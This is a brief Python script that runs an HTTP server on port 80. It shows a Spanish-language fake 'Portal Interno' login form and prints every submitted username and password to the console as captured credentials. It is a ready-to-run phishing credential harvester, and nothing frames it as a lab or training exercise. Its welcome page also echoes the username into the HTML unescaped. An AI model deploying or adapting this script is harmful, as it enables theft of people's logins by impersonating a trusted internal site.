from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse

FORM = b"""<!doctype html><html><head><meta charset='utf-8'><title>Portal Interno</title></head>
<body style='font-family:sans-serif;max-width:420px;margin:3em auto'>
<h2>Portal Interno - Iniciar sesion</h2>
<form method='POST' action='/login'>
<p>Usuario: <input name='username'></p>
<p>Clave: <input name='password' type='password'></p>
<button>Entrar</button>
</form></body></html>"""

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.end_headers()
        self.wfile.write(FORM)
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(n).decode('utf-8', 'replace')
        d = urllib.parse.parse_qs(body)
        u = d.get('username', [''])[0]
        p = d.get('password', [''])[0]
        print(f"\n[*] CREDENCIALES RECIBIDAS -> usuario={u} | clave={p}\n")
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.end_headers()
        self.wfile.write(f"<h3>Bienvenido {u}</h3>".encode())

print("[*] Servidor HTTP escuchando en el puerto 80 ...")
HTTPServer(('0.0.0.0', 80), H).serve_forever()